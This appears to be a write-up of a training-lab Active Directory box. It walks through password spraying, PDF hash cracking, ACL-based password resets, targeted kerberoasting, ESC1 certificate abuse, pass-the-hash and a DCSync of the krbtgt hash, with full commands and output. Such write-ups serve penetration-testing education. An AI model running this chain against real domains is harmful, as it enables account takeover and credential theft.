# Welcome - Write Up

You are a member of the Hack Smarter Red Team. During a phishing engagement, you were able to retrieve credentials for the client's Active Directory environment. Use these credentials to enumerate the environment, elevate your privileges, and demonstrate impact for the client.

### Starting Creds
`e.hills:Il0vemyj0b2025!`

## Network Scan
```bash
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-07 23:47:43Z)
135/tcp  open  msrpc         Microsoft Windows RPC
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-07T23:49:07+00:00; +1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Issuer: commonName=WELCOME-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-07T19:06:24
| Not valid after:  2027-12-07T19:06:24
| MD5:     330c be0e 6498 caf1 3947 4881 e6f4 63a1
| SHA-1:   5e43 f608 4e99 a851 4752 b4bb 80a5 b1cc 2892 4313
|_SHA-256: acd1 b8cc e9f1 09a8 b7cd 5b61 7c69 3b11 50d9 2950 8a38 fc8b 97d6 1601 3cec bb64
445/tcp  open  microsoft-ds?
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Issuer: commonName=WELCOME-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-07T19:06:24
| Not valid after:  2027-12-07T19:06:24
| MD5:     330c be0e 6498 caf1 3947 4881 e6f4 63a1
| SHA-1:   5e43 f608 4e99 a851 4752 b4bb 80a5 b1cc 2892 4313
|_SHA-256: acd1 b8cc e9f1 09a8 b7cd 5b61 7c69 3b11 50d9 2950 8a38 fc8b 97d6 1601 3cec bb64
|_ssl-date: 2026-12-07T23:49:06+00:00; 0s from scanner time.
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-07T23:49:07+00:00; +1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Issuer: commonName=WELCOME-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-07T19:06:24
| Not valid after:  2027-12-07T19:06:24
| MD5:     330c be0e 6498 caf1 3947 4881 e6f4 63a1
| SHA-1:   5e43 f608 4e99 a851 4752 b4bb 80a5 b1cc 2892 4313
|_SHA-256: acd1 b8cc e9f1 09a8 b7cd 5b61 7c69 3b11 50d9 2950 8a38 fc8b 97d6 1601 3cec bb64
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-07T23:49:06+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Issuer: commonName=WELCOME-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-07T19:06:24
| Not valid after:  2027-12-07T19:06:24
| MD5:     330c be0e 6498 caf1 3947 4881 e6f4 63a1
| SHA-1:   5e43 f608 4e99 a851 4752 b4bb 80a5 b1cc 2892 4313
|_SHA-256: acd1 b8cc e9f1 09a8 b7cd 5b61 7c69 3b11 50d9 2950 8a38 fc8b 97d6 1601 3cec bb64
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: WELCOME
|   NetBIOS_Domain_Name: WELCOME
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: WELCOME.local
|   DNS_Computer_Name: DC01.WELCOME.local
|   DNS_Tree_Name: WELCOME.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-07T23:48:27+00:00
|_ssl-date: 2026-12-07T23:49:06+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Issuer: commonName=DC01.WELCOME.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-06T19:15:23
| Not valid after:  2027-06-07T19:15:23
| MD5:     fb42 2312 e5fc 3a6c 049a 869b a634 e174
| SHA-1:   3605 b90f 9dde 936e 6f34 3bc1 324d 2767 e224 0dca
|_SHA-256: 23c8 5f57 ab2b beb8 5253 edc8 0921 493e b680 8d9c 1c12 19c9 fd30 1c80 3be7 dcf9
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

## Enumeration as e.hills

First i look into SMB shares and find a readable share called `Human Resources`.

```bash
$ nxc smb 10.1.110.119 -u e.hills -p 'Il0vemyj0b2025!' --shares
SMB         10.1.110.119    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.110.119    445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025! 
SMB         10.1.110.119    445    DC01             [*] Enumerated shares
SMB         10.1.110.119    445    DC01             Share           Permissions     Remark
SMB         10.1.110.119    445    DC01             -----           -----------     ------
SMB         10.1.110.119    445    DC01             ADMIN$                          Remote Admin
SMB         10.1.110.119    445    DC01             C$                              Default share
SMB         10.1.110.119    445    DC01             Human Resources READ            
SMB         10.1.110.119    445    DC01             IPC$            READ            Remote IPC
SMB         10.1.110.119    445    DC01             NETLOGON        READ            Logon server share 
SMB         10.1.110.119    445    DC01             SYSVOL          READ            Logon server share
```

After looking into this share i find numerous interesting files but only 2 that may hold some valueable information, These being `Welcome Handbook Excerpts.pdf` and `Welcome Start Guide.pdf`. 

```bash
$ smbclient -U "e.hills" //10.1.110.119/"Human Resources" 
WARNING: no network interfaces found
Password for [WORKGROUP\e.hills]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Sep 14 00:20:17 2025
  ..                                  D        0  Sat Sep 13 21:11:19 2025
  Welcome 2025 Holiday Schedule.pdf      A    84715  Sat Sep 13 23:18:12 2025
  Welcome Benefits.pdf                A    81466  Sat Sep 13 23:18:12 2025
  Welcome Handbook Excerpts.pdf       A    82644  Sat Sep 13 23:18:12 2025
  Welcome Performance Review Guide.pdf      A    79823  Sat Sep 13 23:18:12 2025
  Welcome Start Guide.pdf             A    89511  Sat Sep 13 23:18:12 2025

                15568127 blocks of size 4096. 11129081 blocks available
smb: \> get "Welcome Start Guide.pdf"
getting file \Welcome Start Guide.pdf of size 89511 as Welcome Start Guide.pdf (31.7 KiloBytes/sec) (average 31.7 KiloBytes/sec)
smb: \> get "Welcome Handbook Excerpts.pdf"
getting file \Welcome Handbook Excerpts.pdf of size 82644 as Welcome Handbook Excerpts.pdf (69.4 KiloBytes/sec) (average 42.9 KiloBytes/sec)
smb: \> exit
```

Looking at both these files locally the `Welcome Handbook Excerpts.pdf` file reveals nothing too intersting. But the Start Guide file is password protected. As this is a PDF file i can use `pdf2john` to convert it into a hash for cracking.

```bash
$ pdf2john "Welcome Start Guide.pdf" > hash.txt
                                                                                                                                                                                                                  
$ john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
Using default input encoding: UTF-8
Loaded 1 password hash (PDF [MD5 SHA2 RC4/AES 32/64])
Cost 1 (revision) is 4 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
humanresources   (Welcome Start Guide.pdf)     
1g 0:00:00:04 DONE (2026-12-07 22:40) 0.2192g/s 203621p/s 203621c/s 203621C/s humphrey06..huitar
Use the "--show --format=PDF" options to display all of the cracked passwords reliably
Session completed.
```

The file cracked and the password obtained was `humanresources`. Viewing the file revealed a default password off `Welcome2025!@`. Knowing this i dumped a username list and performed a password spray.

<img width="1128" height="520" alt="image" src="https://github.com/user-attachments/assets/dc1c17c1-f067-452b-8ad6-cb04d523986d" />


```bash
$ nxc smb 10.1.110.119 -u e.hills -p 'Il0vemyj0b2025!' --users-export users.txt
SMB         10.1.110.119    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.110.119    445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025! 
SMB         10.1.110.119    445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.1.110.119    445    DC01             Administrator                 2025-09-13 16:24:04 0       Built-in account for administering the computer/domain 
SMB         10.1.110.119    445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain 
SMB         10.1.110.119    445    DC01             krbtgt                        2025-09-13 16:40:39 0       Key Distribution Center Service Account 
SMB         10.1.110.119    445    DC01             e.hills                       2025-09-13 20:41:15 0        
SMB         10.1.110.119    445    DC01             j.crickets                    2025-09-13 20:43:53 0        
SMB         10.1.110.119    445    DC01             e.blanch                      2025-09-13 20:49:13 0        
SMB         10.1.110.119    445    DC01             i.park                        2025-09-14 04:23:03 0       IT Intern 
SMB         10.1.110.119    445    DC01             j.johnson                     2025-09-13 20:58:15 0        
SMB         10.1.110.119    445    DC01             a.harris                      2025-09-13 20:59:13 0        
SMB         10.1.110.119    445    DC01             svc_ca                        2025-09-14 00:19:35 0        
SMB         10.1.110.119    445    DC01             svc_web                       2025-09-13 21:40:40 0       Web Server in Progress 
SMB         10.1.110.119    445    DC01             [*] Enumerated 11 local users: WELCOME
SMB         10.1.110.119    445    DC01             [*] Writing 11 local users to users.txt

$ nxc smb 10.1.110.119 -u users.txt -p 'Welcome2025!@' --continue-on-success   
SMB         10.1.110.119    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) 
SMB         10.1.110.119    445    DC01             [-] WELCOME.local\Administrator:Welcome2025!@ STATUS
SMB         10.1.110.119    445    DC01             [-] WELCOME.local\Guest:Welcome2025!@ STATUS_LOGON_F
SMB         10.1.110.119    445    DC01             [-] WELCOME.local\krbtgt:Welcome2025!@ STATUS_LOGON_
SMB         10.1.110.119    445    DC01             [-] WELCOME.local\e.hills:Welcome2025!@ STATUS_LOGON
SMB         10.1.110.119    445    DC01             [-] WELCOME.local\j.crickets:Welcome2025!@ STATUS_LO
SMB         10.1.110.119    445    DC01             [-] WELCOME.local\e.blanch:Welcome2025!@ STATUS_LOGO
SMB         10.1.110.119    445    DC01             [-] WELCOME.local\i.park:Welcome2025!@ STATUS_LOGON_
SMB         10.1.110.119    445    DC01             [-] WELCOME.local\j.johnson:Welcome2025!@ STATUS_LOG
SMB         10.1.110.119    445    DC01             [+] WELCOME.local\a.harris:Welcome2025!@ 
SMB         10.1.110.119    445    DC01             [-] WELCOME.local\svc_ca:Welcome2025!@ STATUS_LOGON_
SMB         10.1.110.119    445    DC01             [-] WELCOME.local\svc_web:Welcome2025!@ STATUS_LOGON
```

As seen above the user `a.harris` still has the default password set meaning i now have access to this user. First i re-check SMB for any elevated privileges on the last user. However this revealed `a.harris` had the same privileges on the Humand Resource share as `e.hills`

## Enumeration as a.harris

Next i check bloodyAD too see if `a.harris` or `e.hills` has any writable objects. Which revealed that `a.harris` has full control over the user `i.park`
```bash
$ bloodyad --host 10.1.110.119 -d welcome.local -u a.harris -p 'Welcome2025!@' get writable           

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=WELCOME,DC=local
permission: WRITE

distinguishedName: CN=Ian Park,CN=Users,DC=WELCOME,DC=local
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE

distinguishedName: CN=Alice Harris,CN=Users,DC=WELCOME,DC=local
permission: WRITE

distinguishedName: DC=WELCOME.local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=WELCOME,DC=local
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.WELCOME.local,CN=MicrosoftDNS,DC=ForestDnsZones,DC=WELCOME,DC=local
permission: CREATE_CHILD
```

Here there are multiple options to take but i will attempt a targetted kerberost first as this is the least destructive. 

```bash
$ python3 ~/tools/windows/targetedKerberoast.py --dc-ip 10.1.110.119 -d welcome.local -u a.harris -p 'Welcome2025!@' --request-user i.park
[*] Starting kerberoast attacks
[*] Attacking user (i.park)
[+] Printing hash for (i.park)
$krb5tgs$23$*i.park$WELCOME.LOCAL$welcome.local/i.park*$c3a14864ad8a0e9c9d2bc1ce59bf14db$5297b66ede2a70f019cca0be0aafcd6dd92c064f7a19fe770272dced3bef19a6fe8afaab7154267a4a8d1f8a9f72c0b1b465ea694d7fe88316666b7425885be772b5f01a40e10ef4c5bec0f748de6bfeb37295c5317eb558773a609a98df51cca237db3ae9e500a4cc2ed84bdb9fc4f6ac7bcb827554997facb93991bacb560e89df97c47feb70b5baff62bbd2f0965c37da119b086a530ccd149297aba44f66960fc845885192d4137635e534eda249b51ee7e3faa32d4b8ecbc7de469050a76d1a18b9165b3d0fc6167a25a2c7d2682a3130e23b33317254c9dad868e2d200068427a1365117140f78a7df27dd9b5990435eadf9362fd5d0ac7796c4d2ce88b9d30a54f662d33abcaf296d8b20d10d9c7bb379754f4ae809f1899c1387d0a433a1dd363e3ebb0b63810348cd3fba1ac10005d660bf1ed90958676653f3e34973ef38679326e9bac11a27ee4c0134d7e9e4499e370548e9479f1a413f882b9206ef7b751f05807336846bae07a52b760b15553ba4cc64ae76714c5c119e2f5f2b33864c36e022ffae6e97388092575b5629105d715d55dc57efd5d802dd06c92f7a30d5e4a683f899fe17b3c33c4b95e40ee8d841633df280cf5dd0c5777629b826860c4346b433e9da906c49e44e1d24cb86c06330f36eb54aecb1d0aebb8b75d390c3cf87cf0c9bfb7f2b6fcaf8e5eb78e1696115f40e1e98213c797f4c4acf603a1aefb81a454ccfe34eb47bdfc465f0c325dab7a69cdeee3428f3147be54ff421eb857b57153606078b2f46e108ce80731ebf58c34f0010c2298529b5de58b8c119adc2d92bd59c00013747e0e71772ca140d3ceb8152f33e9794d2f99a7411635f2e8ecdcbd709e81fcc4714ad361a3283e62d2baf2ae35c37895d44acbec9606290038d599c676f123b99bee0fa5d154530bd7bdafed5fd085a5272f0a02a44c7af314bbcc51080517c44f4e8162c33a740605c2a6e55e6c8c05e7f7658a96b0113b9e642c53348fcf55872235f7c23a6ab10b6abfaacfea1ea28ee7e34998bc7076cc1154ae9e8349447c71e12c7e25793680d7a14f33bb1c4deb9aa849351ef0c06264cf1e0cceb1bb87c49932b340f165a493979990ee1cab10c876d97db9abd32604b328ced91b50cdabb0a95135685525e476091a88e66fd59d09ea18c9d512c60dc1b83b5540993239084a84dad956b387e1ce1d03e523cde8cfbdf347a7c35dad2cc7d753e4a4552ff42b80acbc8d29f33962fdea8fab142975598d75fdd5b6b4220abf64a1b4f85c5bcaa46561cb94a6aa0a7d1a44b679231536f6f5b018f9030fde69af9cbfb3d402ff03c8bee2db961c4d0888ca9dac0fd1019306c4db82713496e9f4c6cd078bc2e5976905bba6ee57a7082c0342458edf46604c88b7c1fbe45142f56fdfcfa9417fe6930738d5fe76bdfd8c4880f006e725f3d2542c87b8f1836427a551240e6fc1ccb32b199
```
This hash did not crack using `rockyou.txt`

In this case i will change the users password.

```bash
$ bloodyad --host 10.1.110.119 -d welcome.local -u a.harris -p 'Welcome2025!@' set password i.park 'NewPass!23'
[+] Password changed successfully!
```

## Enumeration as i.park

First i will run back through previous steps such as checking SMB for extended privileges and checking if any more objects are writable using this user. 

No extra writbable objects or shares found. I then moved onto testing remote access using Evilwin-Rm and XfreeRDP but was unsuccessful.

This is now a good time to explore other avenues of attack such as ADCS and runnning bloodhound to identify any other potential attack paths.

Certipy returned no values so bloodhound it is.

```bash
$ bloodhound-python -d welcome.local -u i.park -p 'NewPass!23' -c all -ns 10.1.110.119
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: welcome.local
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc01.welcome.local
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.welcome.local
INFO: Found 12 users
INFO: Found 55 groups
INFO: Found 2 gpos
INFO: Found 3 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.WELCOME.local
INFO: Done in 00M 46S
```

Looking at bloodhound i see i have forcePasswordChange over two service account `svc_CA` and `svc_Web`

<img width="1773" height="486" alt="image" src="https://github.com/user-attachments/assets/5f716e7a-08d0-4e3e-8c1e-cc8c59766683" />

I will change both

```bash
$ bloodyad --host 10.1.110.119 -d welcome.local -u i.park -p 'NewPass!23' set password svc_web 'NewPass!23'
[+] Password changed successfully!
                                                                                                        
$ bloodyad --host 10.1.110.119 -d welcome.local -u i.park -p 'NewPass!23' set password svc_ca 'NewPass!23' 
[+] Password changed successfully!
```

Neither user has any outbound edges in Bloodhound. so i will being re-enumerating with each user. 

## Enumeration as SVC_CA

As this user is a CA service account i first check ADCS again.

I then find a ESC1 vulnerable template called `Welcome-Template` which `svc_ca` can enroll as as the administrator.

```bash
$ certipy-ad req -u 'svc_ca' -p 'NewPass!23' -upn "administrator" -dc-ip 10.1.110.119 -ca WELCOME-CA -template Welcome-Template  -key-size 2048
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 22
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
                                                                                                                        
$ certipy-ad auth -dc-ip 10.1.110.119 -domain welcome.local -pfx administrator.pfx       
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator'
[*] Using principal: 'administrator@welcome.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@welcome.local': aad3b435b51404eeaad3b435b51404ee:0cf1b799460a39c852068b7c0574677a
```
I should now be able to authenticate as the admin using a PtH attack or perform a DCSync to obatin full domain compromise.

```bash
$ evil-winrm -i 10.1.110.119 -u administrator -H 0cf1b799460a39c852068b7c0574677a
```

```bash
$ impacket-secretsdump welcome.local/administrator@10.1.110.119 -hashes :0cf1b799460a39c852068b7c0574677a -just-dc-user krbtgt
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:14432c2c1f0865578e8bd1cf6f664544:::
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:15521f807f69a91126d30d300f92d681ca92363357508f693c159da3aafb4774
krbtgt:aes128-cts-hmac-sha1-96:e46ee55f173093290b519bde784ccb75
krbtgt:des-cbc-md5:f2614323028aba64
[*] Cleaning up...
```
